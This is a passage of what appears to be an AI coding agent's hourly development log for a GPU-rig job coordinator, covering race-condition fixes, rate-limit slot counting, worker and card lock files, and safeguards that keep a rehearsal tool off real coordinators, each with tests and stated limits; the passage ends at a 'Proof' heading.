**Found 1: a real gap in the worker and `gpu_run` (product fix).** Both started the GPU program (llama-cli, or the test command) one step *before* the `try` that handles a stop, then started their output-reader thread(s). A stop (`kill`, a closed SSH session, Ctrl-C) landing in that gap skipped the proper stop. The kill-with-parent backstop from 0.5.83 still took the program itself down, but **not anything the program had started**, and `gpu_run` printed "stopped before the test started; no report written" although the test had started. On a busy CPU the gap lasts long enough to hit (starting a thread can wait for the scheduler).
- **Reproduced every time, not by luck:** a new test makes the first thread start after the launch wait on purpose, sends SIGTERM, and has the fake GPU program start a helper of its own. **On 0.5.145: both cases fail** (worker and `gpu_run`; the helper keeps running). **After the fix: both pass.**
- **Fix:** the program is started *inside* the `try` in `app/gpu_run.py` and `app/llm_runner.py`; a reader thread that never started isn't waited for.
- The old `gpu_run` stop test now prints the exit code and `gpu_run`'s own message if the report is missing. This time I had to infer the cause; next time it will say.

**Found 2: a timing guess in a test (test fix).** `test_two_real_exports_at_once_make_one_copy_and_one_plain_refusal` paused export A for a fixed 2 s and assumed export B (a new Python) would be mid-copy by then. Under load B started later, A finished first, and B gave the *other* correct refusal ("already exists"). A now waits until B says it is mid-copy (at most 60 s). **Shown:** with B started 2.5 s late on purpose, old test 3 of 3 fail, new test 3 of 3 pass.

**Proof**
- `tests/test_child_stop.py`: 19 passed (2 new). Under two CPU-burning programs, the changed tests: **20 of 20 runs passed**.
- Lint (ruff): clean on the 4 changed files.
- **Full suite in one process like CI (umask 002, `ulimit -n 1024`): 4,060 passed, 4 skipped, 0 failed** (14 min, while a second full run used the same 2 cores).
- Full suite, 4 in parallel: before the fixes **2 failed** (the two above); after, both pass, but 2 *other* tests failed in that run (below), which ran alongside the CI-style run, so far heavier load than any earlier session used.

**Honest limits / leads for next time**
- **`test_guess_slots`, now with data.** Last session's mystery came back as a sibling: `test_a_burst_of_wrong_operator_tokens_is_checked_at_most_limit_times` saw **9** wrong tokens checked instead of 10. The captured log has exactly 9 "operator auth refused" lines, so one request took a guess slot and **never reached the token check**, yet it held the slot long enough for others to be turned away. Nothing in the code runs between the two except the route on a worker thread. I don't know why yet; not patched blind. Its effect, if real, is on the safe side (fewer guesses checked, not more).
- **`test_registry_lock.py::test_with_replace_the_later_pin_wins_and_says_so`** failed once in that same overloaded run (second `pin` exited 2). Not investigated this hour.
- Earlier today: no repeat of the old `test_guess_slots` failure in 30 tries under load; open-file limits ruled out (20,000 here, peak use was 1,670).
- A stop that lands *inside* `subprocess.Popen` itself still relies on the backstop alone; that window closes before the program runs any code of its own.
- Nothing ran on a GPU.

**What you learned**
1. **A "race" is two things whose order isn't guaranteed.** Here: "the stop arrives" vs "the code that handles stops is ready". If the stop can win, sooner or later it will.
2. **Start the risky thing inside the safety net, not just before it.** One line of code between "started the program" and "now I'm watching for stops" was enough of a hole.
3. **To catch a rare bug, make it happen every time.** Holding the gap open on purpose turned a 1-in-4,000 failure into a test that fails 2 of 2 on the old code.
4. **Wait for the thing, not for a number of seconds.** "Sleep 2 s and hope the other program is ready" breaks on a slow machine; "wait until it says it's ready" doesn't.
5. **A busier machine finds more bugs.** Every load level tried so far (2 parallel, 4 parallel, 4 parallel plus a second suite) found something new, and each one was real.

## 2026-12-11 — 0.5.147: ten wrong tokens means ten, even on a busy machine (`guess-slot-v2`, `test-overlap-v2`)

**Why this, this hour.** CI on 0.5.146 (`7a5916e`) is green (test, vulns, Netlify checks), PR #5 has no conflicts, `main` hasn't moved, and every unchecked task still needs the rig or a decision from you. Last hour left two leads from a heavily loaded test run: `test_guess_slots` checking **9** wrong tokens instead of 10, and `test_registry_lock`'s "later pin wins" failing once. Both are now explained and fixed.

**Lead 1: the lock-out counted a failed guess twice for a moment (coordinator fix, `guess-slot-v2`).**
- **Reproduced first, not patched blind.** A scratch script fired the test's burst (80 wrong operator tokens at once at a real uvicorn server) over and over. With 2 CPU burners: 0 bad in 60. With 4 burners and two copies running: bad bursts showed up, always `403: 8` or `9`, the rest `429`. Counted run on the old code: **3 of 400 bursts** (plus 6 in an earlier run that was cut off before it printed a total).
- **Cause.** Since 0.5.62 a request carrying a token takes a "guess slot" before its token is compared, and gives it back in the middleware's `finally`. But the failure is recorded *earlier*, in the error handler. Between those two moments the same request counts as a failure **and** as a slot in use. Any guess arriving in that gap sees "10 used" when only 9 were checked. On an idle machine the gap is microseconds; on a busy one it's long enough.
- **Shown deterministically** with the real limiter, limit 2: one guess takes a slot, fails, and before it gives the slot back a second guess is refused (`too_many_at_once`) after just **1** check.
- **Fix.** The error handler now turns the slot into the failure in one locked step (`record_auth_failure(client, slot_taken=True)` in `app/rate_limit.py`) and marks it given back (`request.state.guess_slot`, shared with the middleware through the request's scope), so the middleware never gives it back a second time. Worker keys and enrollment codes never take slots, so they pass `slot_taken=False` and nothing changes for rigs.
- **Which way did it err?** The safe way: fewer guesses checked, never more. But the limit wasn't the number you set, and a right token arriving in that gap got "too many login attempts at once" although you weren't at your limit.

**Lead 2: a test that guessed how fast Python starts (test fix, `test-overlap-v2`).** Four tests in `tests/test_registry_lock.py` paused the first `pin` for 1–1.5 s after hashing and assumed the second `pin`, a brand-new Python process, finished inside that window. Two of them check *who wins*, so a slow start flips the answer: the first `pin` saves, the second finds a different file already pinned and exits 2 — exactly last hour's failure. Now the first `pin` waits for a "go" line from the test.

**Proof**
- `tests/test_guess_slots.py`: 5 new tests (slot becomes the failure in one step; a failure without a slot leaves other slots alone; the overflow entry used past 50,000 clients; through the real app the slot is already gone when the failure is counted; through the real app a slot is never given back twice). **3 fail on the old code**; the other 2 guard against the fix overreaching.
- Broke the fix on purpose 6 ways (handler passes no slot, handler keeps the flag, middleware ignores the flag, limiter ignores `slot_taken`, middleware never sets the flag, overflow slot freed on the wrong entry): **6 of 6 caught.**
- Same heavy load after the fix: **0 of 400** bursts bad (before: 3 of 400). Rare either way, so the deterministic tests above are the real evidence; the load run agrees with them.
- Registry tests with the second `pin` started 2.5 s late on purpose: **old file 2 of 4 fail in 3 of 3 rounds** (including last hour's test), **new file 4 of 4 pass**. Two deliberate breaks of the real code still fail them: a registry read made before the slow hash (5 tests fail) and no lock at all (5 tests fail).
- Checked the sibling lock tests (`release`, `publish`, `gallery`) for the same guess: they pause *while holding* the lock, so the lock itself keeps the order; their "it really waited" timings are measured from before the second program starts, so a slow start only makes the number bigger. Not flaky; left alone.
- Lint (ruff): the two test files are clean; `app/main.py` and `app/rate_limit.py` only show import-order notes that were already there (CI doesn't run ruff).
- **Full suite in one process like CI (umask 002, `ulimit -n 1024`): 4,065 passed, 4 skipped, 0 failed** (9 m 44 s; before: 4,060). A first full run in this fresh sandbox had 1 failure, `test_this_test_run_s_own_python_is_safe`: running under umask 002, pytest wrote its own `.pyc` caches (and the new venv's cache folders) group-writable *during* the run, and that safety check rightly flagged them. Nothing in the code; removing group write fixed it, and the second run above was clean. Worth knowing for the rig: on a shared machine with umask 002, the worker would refuse to start for the same reason, which is what it should do.

**Honest limits.** The flag rides on Starlette's shared request scope; if a future Starlette stopped sharing it, the handler would see no slot and the code falls back to exactly the 0.5.146 behaviour (safe side), and the "moment the failure is counted" test would fail and say so. Nothing ran on a GPU.

**What you learned**
1. **Counting something twice is a bug even when it errs on the safe side.** Here the guard got stricter than you asked, at random, under load. Next time the same double count could sit somewhere it lets *more* through.
2. **"In the same locked step" is the fix for most of these.** If two numbers must change together (slot down, failure up), change them inside one lock, or someone can look between the two changes.
3. **Rare bugs need volume and pressure to show up.** 60 tries on a calm machine: nothing. Hundreds of tries with the CPU flooded: a handful. Then a tiny deterministic test that holds the gap open makes it fail every time.
4. **A test that waits for a clock is guessing; a test that waits for a signal knows.** "Sleep 1.5 s and hope the other program is done" became "wait until I say go".
5. **Check what a test actually protects.** Removing the lock didn't break the four overlap tests — because they guard the *re-read after the hash*, and other tests guard the lock. Knowing which test covers which part tells you where the gaps are.

## 2026-12-11 — 0.5.148: one worker per rig key at a time (`worker-lock-v1`, code audit seventy-sixth pass)

**Why this, this hour.** CI on 0.5.147 (`acb4467`) is green (test, vulns, Netlify checks), PR #5 has no conflicts, `main` hasn't moved, and every unchecked task still needs the rig or a decision from you. So, another audit pass, this time on how a rig owner will actually *run* the worker. It stops when the queue is empty ("No queued jobs."), so you'd naturally restart it from cron every minute, a `while true` loop, or a second terminal. An AI job can take minutes. What happens when the next start lands while the last run is still busy?

**Shown before (0.5.147), with real processes.** Real uvicorn coordinator, the real `demo_worker.py`, a fake llama-cli that logs each run (3 s each, `LLM_VK_DEVICE=0`), 4 AI jobs. After enrolling `rig-a`, two runs of it started together:

```
start 839 ...93.60 card=0
start 841 ...93.62 card=0      <- two llama-cli runs on card 0 at the same moment
most llama-cli runs on card 0 at the same moment: 2
```

Both runs got AI jobs with the same key. The coordinator gives one rig id as many leases as it asks for. On a real RX 470 that's two copies of the model in one card's memory: the second fails to load, or both crawl and time out. Then the leases run out, the coordinator sees one rig holding two jobs at once, and the model files the rig reports with each request (`rig-fit-v1`) flip between whatever each run said last.

**Fix (`app/worker_lock.py`, `demo_worker.py`).** The worker holds an exclusive lock on `<key file>.lock` (default `data/worker-<id>.key.lock`) from before its first request until it exits. A second run with the same key **stops at once, before contacting the coordinator**, exit code **2**:

```
Stopped: another worker with this key is already running on this machine (process 910,
started 2026-12-11T18:12:53Z). Nothing was done; this run is skipped. ...
```

- **It doesn't queue up and wait.** A line of waiting runs would all jump onto the card the moment the first finished.
- **The lock file follows the same rules as the other locks:** owner-only, planted links refused, pipes refused, files or folders others can change refused, only a strict `pid=... since=...` note ever printed.
- **llama-cli never inherits it** (close-on-exec).
- **The OS drops it when the worker ends for any reason**, `kill -9` included, so a crash never locks the rig out.
- **One key per card still works:** rigs with different keys don't block each other.

**Proof**
- **Same run after the fix:** one run did all the jobs one at a time; the other printed the message above, exited 2 and sent nothing. Log: one llama-cli at a time.
- `tests/test_worker_lock.py`: **15 tests.**
  - **The 4 that run the worker fail on the old code**, including the real-process run above, kept as a test (real uvicorn, two real worker processes, a fake llama-cli that also checks it isn't holding the lock).
  - The other 11 test the lock itself: refusing another process and the same process; different keys being fine; freed after SIGTERM and `kill -9`; owner-only file and new folder; not inherited; planted link; pipe; file or folder others can change; a hostile note never printed.
- **Broke the new code on purpose 12 ways:** shared instead of exclusive, links followed, no file checks, no folder checks, raw note printed, one lock for all keys, no note, exit 1 instead of 2, lock dropped before the work, never released, unsafe file ignored, close-on-exec removed. **11 caught.** The 12th changes nothing, because Python already opens every file close-on-exec (checked: `os.get_inheritable` is `False` without the flag), so the flag is just a second fence.
- Lint (ruff): the new module and test file are clean. `demo_worker.py` only shows its existing import-layout note (CI doesn't run ruff).
- **Full suite (one process, `ulimit -n 1024`): 4,080 passed, 4 skipped, 0 failed** (13 m 42 s; before: 4,065 + the 15 new ones). Doc-reading tests re-run after the doc edits: pass.

**Honest limits / lead for next time.** Advisory `flock`: same machine only, no lock on Windows, not reliable for a key file on a network drive. **Not covered: two rigs with *different* keys pointed at the same card** (`LLM_VK_DEVICE` the same, or unset on both on a two-card box). That's the next slice (new unchecked line in TASKS and ROADMAP). A copy of the key file under another name gets its own lock. Nothing ran on a GPU.

**What you learned**
1. **Think about how people will really run your program, not just what it does once.** "It stops when the queue is empty" quietly means "people will restart it on a timer", and timers don't wait for the last run to finish.
2. **A lock file is a "someone's in here" sign on a door.** The first run hangs the sign; the second run sees it and leaves. The OS takes the sign down when the first run ends, even if it crashes.
3. **Skip, don't queue.** If the second run waited in line, a backlog of runs would pile onto the card the moment it was free. For a timer-driven job, "skipped this turn" (exit 2) is the right answer.
4. **Fail before you touch anything.** The second run stops before it sends its key or takes a job, so nothing needs cleaning up afterwards.
5. **Some deliberate breaks change nothing, and that's worth knowing.** Removing the close-on-exec flag didn't break a test because Python already sets it. That tells you which protection is actually doing the work.

## 2026-12-11 — 0.5.149: one AI worker per GPU card (`card-lock-v1`, code audit seventy-seventh pass)

**Why this, this hour.** CI on 0.5.148 (`6eed51d`) is green (test, vulns, Netlify checks), PR #5 has no conflicts (it only waits for your review), `main` hasn't moved, and every other unchecked task needs the rig or a decision from you. Last hour left one lead: the key lock stops the *same* rig running twice, but not two rigs with *their own* keys pointed at the same card.

**Shown before (0.5.148), with real processes.** Real uvicorn coordinator, two real workers (`rig-a`, `rig-b`, each enrolled with its own key), a fake llama-cli that logs each run (1.5 s each), 4 AI jobs, both rigs started together:

```
both LLM_VK_DEVICE=0      exit codes [0, 0]
  card=0  0.00s ->  1.50s
  card=0  0.01s ->  1.51s     <- two llama-cli runs on card 0 at once
  card=0  1.54s ->  3.04s
  card=0  1.55s ->  3.05s     <- and again
both unset                exit codes [0, 0]   (same pattern, llama.cpp picks the card)
```

How that happens for real: one `.env` copied to both rigs, or no card number on either on the two-card box. On a 4 GB RX 470 that's two copies of the model in one card's memory: the second fails to load, or both crawl past the time limit and the jobs bounce.

**Fix (`app/card_lock.py`, `demo_worker.py`).** A worker that will offer AI jobs on a GPU locks its card from before its first request until it exits:
- `LLM_VK_DEVICE=N` → locks card N only. Rigs on different cards still run side by side.
- Unset → locks **every card** (llama.cpp may use any of them).
- No AI jobs, or CPU only (`LLM_GPU_LAYERS=0`) → locks nothing.
- A second rig for a busy card **stops at once, before contacting the coordinator**, exit **2**, with a message naming the card and the process using it, and what to change (`LLM_VK_DEVICE=1` for the other rig).
- The locks live in one folder per Linux account (`~/.local/state/bnh/cards`, or `BNH_CARD_LOCK_DIR`), so it works whatever folder each rig runs from.
- What a run offers the coordinator is now decided once, under the lock, so a model pinned a moment later can't sneak AI jobs into a run that holds no card.
- Same safety rules as the key lock: owner-only, no planted links or pipes, only a strict `pid=... since=...` note printed, never inherited by llama-cli, dropped by the OS on any exit.
- Small refactor: the key lock's safe "open a lock file" and "write the note" steps are now shared helpers (`worker_lock.open_lock_file`, `write_note`, `holder`); its 15 tests pass unchanged.

**Proof**
- **Same run after the fix:** card 0: exit codes `[0, 2]`, runs at 0.00, 1.54, 3.08, 4.61 s (one at a time, all 4 jobs done). Unset: `[0, 2]`, same. Cards 0 and 1: both exit 0, both cards used.
- `tests/test_card_lock.py`: **31 tests; 7 fail on the old worker**, including all 3 real-process runs (both card 0, both unset, card 0 + unset). The rest test the lock itself (other process and same process refused, different cards fine, unset blocks every card and is blocked by any card, freed after SIGTERM and `kill -9`, owner-only, not inherited, planted links, pipes, files and folders others can change, hostile notes never printed, relative folder refused) and the worker (busy card → exit 2 with nothing sent; card held while working and freed after; CPU-only and no-AI rigs take no lock; offers decided once; unsafe lock folder → plain "Stopped:" message).
- **Broke the new code on purpose 15 ways** (card rig locks every card; unset rig locks shared or nothing; one file for all cards; no folder check; links followed; raw note printed; busy card never named; relative folder accepted; setting ignored; CPU-only or no-AI rig still locks; offers decided again after the lock; lock dropped before the work; exit 1 instead of 2): **15 of 15 caught.**
- `tests/conftest.py` now points every test run's card locks at its own temporary folder, so two test runs at once (or a real rig on the same machine) can't make each other's workers stop.
- Lint (ruff): new module, new tests, `worker_lock.py` and `conftest.py` clean.
- **Full suite (one process, umask 022, `ulimit -n 1024`): 4,111 passed, 4 skipped, 0 failed** (11 m 10 s; before: 4,080 + the 31 new ones).

**Honest limits / lead for next time.** Same machine and same Linux account only. Card numbers are Vulkan's (`LLM_VK_DEVICE`), not the `card0`/`card1` names `gpu_run` uses. `repeat_check collect` and `gpu_run` don't take the card lock yet (new unchecked line in TASKS and ROADMAP), so don't run them on a card a worker is using. Nothing ran on a GPU.

**What you learned**
1. **Fix the whole class, not just the example.** Last hour fixed "same rig twice". The real danger was "two jobs on one card", and a different rig can cause that too. Ask what the *resource* is (the card) and lock that.
2. **"Not set" should mean "the cautious thing".** With no card number, llama.cpp might use any card, so the lock treats it as "every card". Guessing "probably card 0" would leave a hole.
3. **Shared vs exclusive locks are like a meeting room and a building.** Card rigs each book one room (exclusive) and show a pass at the front door (shared). The "every card" rig needs the whole building, so it can't get in while anyone has a pass, and nobody gets a pass while it's inside.
4. **Decide once, then act on that decision.** The worker used to ask "what can I run?" twice. If the answer changed in between, it could lock nothing and still offer AI jobs. Asking once closes that gap.
5. **Tests must never touch the real thing.** The test run now keeps its locks in a throwaway folder, so running tests on the rig can't block the real workers (and the other way round).

## 2026-12-11 — 0.5.150: repeat checks and GPU recordings wait their turn for a card (`card-lock-v2`)

**Why this, this hour.** CI on 0.5.149 (`7ad6ca8`) is green (test, vulns, Netlify checks), PR #5 has no conflicts (it only waits for your review), `main` hasn't moved, and every other unchecked task needs the rig or a decision from you. Last hour left one lead: the card lock covered workers, but not the two rig tools that also put work on a card.

**The problem, in plain words.** Two tools run things on a card besides the worker:
- `repeat_check collect` runs the AI model N times, exactly like a worker. Next to a worker on the same card, that's two copies of the model in one 4 GB card.
- `gpu_run` records a test while reading every card's sensors, to answer "which card actually did the work?". If a worker was busy on the *other* card at the time, the recording said "other cards were busy too" or "the test most likely ran on the other card": wrong evidence from the tool whose job is evidence.

**Shown before (0.5.149), by the new tests.** Another process held card 0's lock. `repeat_check collect` ran anyway; a fake llama-cli that, from its own process, tried to take cards 0 and 1 *during* the repeat check answered `card0=free card1=free`, so nothing stopped another program joining in. `gpu_run` ran its test with card 0, card 1 or every card held. **16 of the 19 new tests fail on 0.5.149.**

**Fix (`app/repeat_check.py`, `app/gpu_run.py`, `app/card_lock.py`).**
- `repeat_check collect` uses **the worker's own rule**: `LLM_VK_DEVICE=N` locks card N, unset locks every card, CPU only (`LLM_GPU_LAYERS=0`) locks nothing. Taken after the job is checked and before the answers folder is made; held until the record is written; freed on any exit.
- `gpu_run` locks **every card**. Two reasons: its `card0`/`card1` names come from Linux (sysfs) and don't reliably match the Vulkan numbers the lock uses, and it reads every card, so work on *any* card spoils the reading.
- A busy card: **nothing runs, nothing is written** (no answers folder, no report), exit **2**, the card and process named.
- The busy message used to say "another worker... every card (LLM_VK_DEVICE not set)". Wrong when the holder is a recording, so it now says "another worker or rig tool (gpu_run, repeat_check collect)" and "every card", and tells you to stop the worker before a recording. Rule renamed `card-lock-v2`.
- Both records now say which lock they held (`"card_lock": {"rule": "card-lock-v2", "cards": "card 0"}`). Old repeat-check folders still load.

**Proof**
- **Real command line, this machine:** with card 0 held by another process, `python -m app.gpu_run --card card1 --out run1.json -- /bin/true` printed `refused: another worker or rig tool (gpu_run, repeat_check collect) on this machine is already using card 0 (process 2075, started 2026-12-11T20:17:46Z). Nothing was done; ...` and exited **2**, no report written. Once the holder ended, the same command exited 0 and the report says `"card_lock": {"cards": "every card", "rule": "card-lock-v2"}`.
- `tests/test_card_lock_tools.py`: **19 tests, 16 fail on 0.5.149.** Repeat check refused on a busy card in 4 combinations (same card, unset vs card 0, card 1 vs unset, both unset) with no folder made and llama-cli never started; `main` exits 2 and names the process; another card still runs; while it runs, the fake llama-cli sees its card busy (and both cards busy when unset); the card is freed after a stop; CPU-only takes nothing; an unsafe lock folder is a plain refusal and a planted link's target is untouched. `gpu_run` refused while card 0, card 1 or every card is held, `main` exits 2 with no report; the test command sees both cards busy while it runs; both are free after. The old tests' 3 wording checks were updated to the new message.
- **Broke the new code on purpose 14 ways** (unset locks nothing, CPU-only still locks, lock dropped before running, always card 0, busy card as a traceback, unsafe folder ignored, repeat-check record missing the lock, `gpu_run` locking only its own sysfs number, no lock at all, lock dropped before the test, `gpu_run` report missing the lock, the two old wordings): **14 of 14 caught.**
- Lint (ruff): changed modules and tests clean.
- **Full suite (one process, umask 022, `ulimit -n 1024`): 4,130 passed, 4 skipped, 0 failed** (13 m 52 s; before: 4,111 + the 19 new ones). The 567 tests that read the docs or `.env.example` were run again after the doc edits: all pass.

**Honest limits.** Same as the card lock: advisory, same machine and same Linux account, no Windows. Don't wrap a worker or `repeat_check collect` inside `gpu_run` (record llama-cli directly): the recording already holds every card, so the inner one would be refused. Nothing ran on a GPU.

**What you learned**
1. **A lock only works if everyone who uses the thing takes it.** Last hour's lock covered workers; two other tools used the card without asking. Before trusting a lock, list *every* program that touches the resource.
2. **Measuring needs a quiet room.** `gpu_run` isn't just "using a card", it's watching all of them. So it takes every card, the way you'd clear a room before recording sound.
3. **When names don't match, take the safe, bigger lock.** Linux calls a card `card1`, Vulkan might call it device 0. Rather than guess the mapping, `gpu_run` locks them all.
4. **Error messages should fit every case they can appear in.** "Another worker... LLM_VK_DEVICE not set" was true last hour and misleading now. When a new program can cause a message, reread the message.
5. **Prove a lock is held from the outside.** The fake llama-cli tried to grab the cards from its own process during the run. That shows what a *different* program sees, which is what matters.

## 2026-12-11 — 0.5.151: CI fix, busy messages name the right process (`holder-note-v1`, `test-root-v1`)

**Why this session:** the open PR (#5) had failing CI. On GitHub the 0.5.150 push ran the 4,129 tests twice: one run had **2 failures**, the other **1** (the root test failed in both; the lock-message test in only one, so it was timing-dependent). Rule from the task list: fix failing CI first. The suite passes on this machine because tests run here as root, which hid both.

**What was wrong (both reproduced before any fix)**
1. `test_root_is_a_note_not_a_failure`: the test pretended to be root by swapping Python's `os.geteuid` for the *whole program*. Since 0.5.150, `gpu_run` also checks that the card-lock folder belongs to you. On GitHub's non-root runner that check now saw "you are root (fake), the folder belongs to uid 1001 (real)" and refused. **Reproduced** by pretending the whole run is user `nobody` with a folder `nobody` owns: the old test fails with CI's exact message.
2. `test_two_real_runs_of_one_rig_...`: two workers started at once; the loser's message should name the winner's process, but said nobody. The winner locks the file first and writes its `pid=... since=...` note a moment later; the loser read the file in that gap. Worse, the *previous* run's note sits in the file until the winner overwrites it, so the loser could also name a process that had already ended. **Reproduced** with a test that holds the lock and writes the note 0.2 s late: fails on 0.5.150 with CI's exact message.

**What shipped**
- `app/worker_lock.py`: a refused run re-reads the holder's note for up to 1 s (`NOTE_WAIT`) and shows it only if it's exactly `pid=N since=T` **and** process N still exists (checked with signal 0, which tests without sending anything). Shared by the worker lock and the card lock. The lock itself still never waits.
- `app/gpu_run.py`: `running_as_root()` is its own small function; the test fakes only that.
- `tests/test_worker_lock.py`: 3 new tests. A finished run's note is never shown; plain text around a real note is never shown (closes an older gap: the strange-note test's text is non-ASCII, so it was stopped before the pattern was ever checked); a note written 0.2 s late is still named.

**Proof**
- New tests: **2 of 3 fail on 0.5.150** (the third covers the older gap). Root test: old version fails, new passes, under the "run as `nobody`" emulation.
- **Broke the fix on purpose 4 ways** (no "still exists" check, no re-read, "every process exists", a loose pattern instead of an exact one): **4 of 4 caught.**
- The two end-to-end lock tests (real coordinator, real workers, fake llama-cli) run **5 times in a row: 5 of 5 passed.**
- Lint (ruff): changed files clean.
- **Full suite (one process, umask 022, `ulimit -n 1024`): 4,133 passed, 4 skipped, 0 failed** (10 m 27 s; 4,130 before + the 3 new ones).

**Honest limits.** Process ids get reused, so a very old note could in rare cases name a live but unrelated program. A refused run whose note can't be read now takes up to 1 s longer to print. Test and message fix only: nothing about *what* is locked changed. Nothing ran on a GPU.

**What you learned**
1. **"Works on my machine" can be because of who you are.** These tests passed here because this machine runs as root, and failed on GitHub, which doesn't. If a check is about *who owns a file*, test as a normal user too.
2. **Fake as little as possible.** Pretending the whole program is root also fooled an unrelated safety check. Faking one small function (`running_as_root`) changes only what the test is about.
3. **Lock first, then write your name, leaves a gap.** Anyone who looks in between sees an empty name tag, or yesterday's. The fix is to look again briefly and ignore name tags of people who already left.
4. **A test that fails only sometimes is still a real bug.** One failure appeared in one CI run but not the other. That's timing, and timing bugs are the ones that show up on real rigs under load.
5. **Check your tests by breaking the code.** Breaking the pattern check showed an old test wasn't testing what its name said. One extra test closed that gap.

## 2026-12-11 — 0.5.152: the rehearsal only runs on a test coordinator (`rehearsal-target-v1`, code audit seventy-eighth pass)

**Why this, this hour.** CI on 0.5.151 (`fc5ac36`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts and `main` is already merged in. Every unchecked task still needs the rig or a decision from you, so another audit pass. This time: the operator tool you'd reach for first when the rig is set up, `python -m app.rehearsal --url`. It enrolls two pretend workers and queues small jobs that earn simulated points. Its own help text said to run it "on the rig, before the real workers start". What if it's pointed at the *real* coordinator?

**What was wrong (shown on 0.5.151 before any fix)**
- Its only safety check was "nothing queued right now". With a real rig registered and polling (and the queue empty at that moment), it ran all 28 checks. A polling rig could be handed a rehearsal job between "queue" and "claim".
- Afterwards the real ledger held two made-up owners (`rehearsal-...-owner0/1`) with **5 confirmed points**. `GET /v1/rewards/report` listed them right beside the real rig, ready to be signed and posted in the public logbook.
- A rig that had done real work and was then revoked didn't stop it either.

**What shipped**
- `app/rehearsal.py`: before enrolling anything, it now refuses (exit 1, `STOPPED: ...`, nothing enrolled, nothing queued) while **any rig is registered and not revoked** (polling, just registered, or offline for days), or while the ledger holds **any accepted result from a worker that isn't a rehearsal worker** (only the exact shape `rehearsal-<id>-gpu0/1` counts). It reads the operator's live ledger 1,000 results a page; more than 20,000 results means "not a test ledger".
- Leftover workers from an interrupted rehearsal count as live too, and the message gives the fix (`python -m app.workers revoke <worker_id>`).
- A ledger that only ever saw rehearsals can be rehearsed on again and again.
- After a `--url` run the summary says: "That coordinator's ledger now holds rehearsal workers and points: keep it for rehearsals, and run the real one with its own DATABASE_PATH." Reports carry `target_rule: rehearsal-target-v1`.
- Help text, README and USER_TODO now say: a separate test coordinator (own `DATABASE_PATH`, e.g. port 8001), never the real one.

**Proof**
- `tests/test_rehearsal_target.py`: **11 tests, 10 fail on 0.5.151** (the 11th, three runs in a row on one test ledger, passes on both, as it should).
- **Broke the new code on purpose 13 ways** (live-rig check off, results scan skipped, every result counted as a rehearsal's, any `gpuN` accepted, only page 1 read, the size limit passing, `run_id` unchecked, summary line dropped, revoked rigs counted as live, only "active" rigs counted, `target_rule` dropped, message not naming `DATABASE_PATH`, `$` instead of `\Z`): **12 of 13 caught.** The 13th changes nothing because the pattern is only used with `fullmatch`. The first round missed "only active rigs counted"; a new test case (a rig offline for two days) now catches it.
- **Real `uvicorn` coordinator** on this cloud machine: 3 rehearsals in a row, 28 of 28 each; a real demo worker registered and did a job, the 4th was refused ("1 rig(s) are registered and not revoked"); after revoking it, the 5th was refused ("1 result(s) from workers that aren't rehearsal workers"). No tracebacks in the coordinator log.
- Lint (ruff): changed files clean.
- **Also fixed a test that failed in every venv** (`test-venv-v1`). The first full run here had 1 failure: `test_gpu_run_holds_every_card_while_the_test_runs_and_frees_them_after`. `gpu_run` starts its test command through the program's real path with an empty environment (on purpose), so inside a venv (the Quick start uses one) `python3` became the system Python and the probe couldn't import `httpx`. CI doesn't use a venv, so it passed there. Reproduced 5 of 5 times before the fix; the probe now carries the test run's import path, 3 of 3 passes after. Test-only change.
- **Full suite (one process, in a venv, umask 022, `ulimit -n 1024`): 4,144 passed, 4 skipped, 0 failed** (12 m 51 s; 4,133 before + the 11 new ones).

**Honest limits.** It trusts what the coordinator tells it, so it stops a slip, not a lie. An enrollment code made but not yet used doesn't stop it (a rig registering *during* the run is only caught if it's handed a rehearsal job, which already made it stop). A real coordinator that has never had a rig passes, and then the rehearsal's results stay in its ledger; that's why the docs now say "separate `DATABASE_PATH`". Software only; nothing ran on a GPU.

**What you learned**
1. **A test tool is a real client.** The rehearsal pretends to be two rigs, but the coordinator can't tell pretend from real, so its points were real (simulated) points in the real books.
2. **Check where you are before you act.** "Nothing queued right now" was a snapshot of one second. "Has anyone real ever been here?" (rigs, results) is a much better sign of which coordinator you're talking to.
3. **"Active" isn't the same as "exists".** A rig that's offline for two days isn't active, but it will come back and it's still in the books. The first version of the fix counted only active rigs and a deliberate break proved the tests didn't notice, so a test was added.
4. **Help text is part of the safety.** The old help said "on the rig, before the real workers start", which pointed people straight at the mistake. Fixing the words matters as much as fixing the code.
5. **Keep test data and real data in separate files.** One `DATABASE_PATH` per purpose is the simplest rule that makes this whole class of mix-ups impossible.
6. **Where you run tests changes what they test.** A test passed on GitHub and failed in every venv, because one program deliberately starts with a clean environment and a venv's packages live in that environment. Run the suite the way your users will, too.

## 2026-12-11 — 0.5.153: the rehearsal waits for unused enrollment codes and reports rigs that join mid-run (`rehearsal-target-v2`, code audit seventy-ninth pass)

**Why this, this hour.** CI on 0.5.152 (`f9d161e`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it only waits for your review) and `main` is already merged in. Every unchecked task still needs the rig or a decision from you. Last hour's entry left one gap under "Honest limits": an enrollment code made but not yet used didn't stop the rehearsal. This closes it.

**The problem, in plain words.** You make a code for a friend's rig (`python -m app.workers enroll --owner friend`) and send it to them. Until they use it, the coordinator has no rig and no results, so last hour's checks said "this looks like a test coordinator" and let the rehearsal run. If your friend's rig registered during those ~10 seconds, it could take a rehearsal job and earn points next to the two made-up rehearsal owners, and the report would still say "all passed".

**Shown before (0.5.152), by the new tests.** With one unused code waiting: the rehearsal ran all 28 checks. A rig that registered in the middle of the run, or a code made during it: report still "all passed". Operator health had no way to see waiting codes at all. **All 11 new tests fail on 0.5.152.**

**What shipped**
- `app/ledger.py`: operator health (`GET /v1/operator/health`) has a new read-only `enrollments` block: `unused` (made, not used, not expired) and `last_expires_at`.
- `app/rehearsal.py` (`rehearsal-target-v2`):
  - **Refuses while a code waits** (exit 1, `STOPPED: ...`; nothing enrolled, nothing queued, not even a code made). The message gives the expiry time, for a test coordinator where that's the only reason.
  - **A coordinator that doesn't report the block is refused too.** It can't rule out a waiting code, and "not known" should mean "careful".
  - **Looks again at the end.** After revoking its own workers, a rig that registered or a code made during the run fails the new `no_rig_joined` check. Its own workers whose revoke failed aren't blamed on a joiner (`workers_revoked` already reports those). If that last read fails, the run stops with a clear "... at the end" message instead of crashing.
  - **Its own codes last 60 s** (the shortest allowed; was 600 s). A code left by a run cut off between "make code" and "register" now blocks the next rehearsal for one minute, not ten.
  - 29 checks per run now (28 + `no_rig_joined`).
- Docs: prototype README (new section, check count, refusal list), USER_TODO (what `no_rig_joined` failing means for you), TASKS, ROADMAP, changelog.

**Proof**
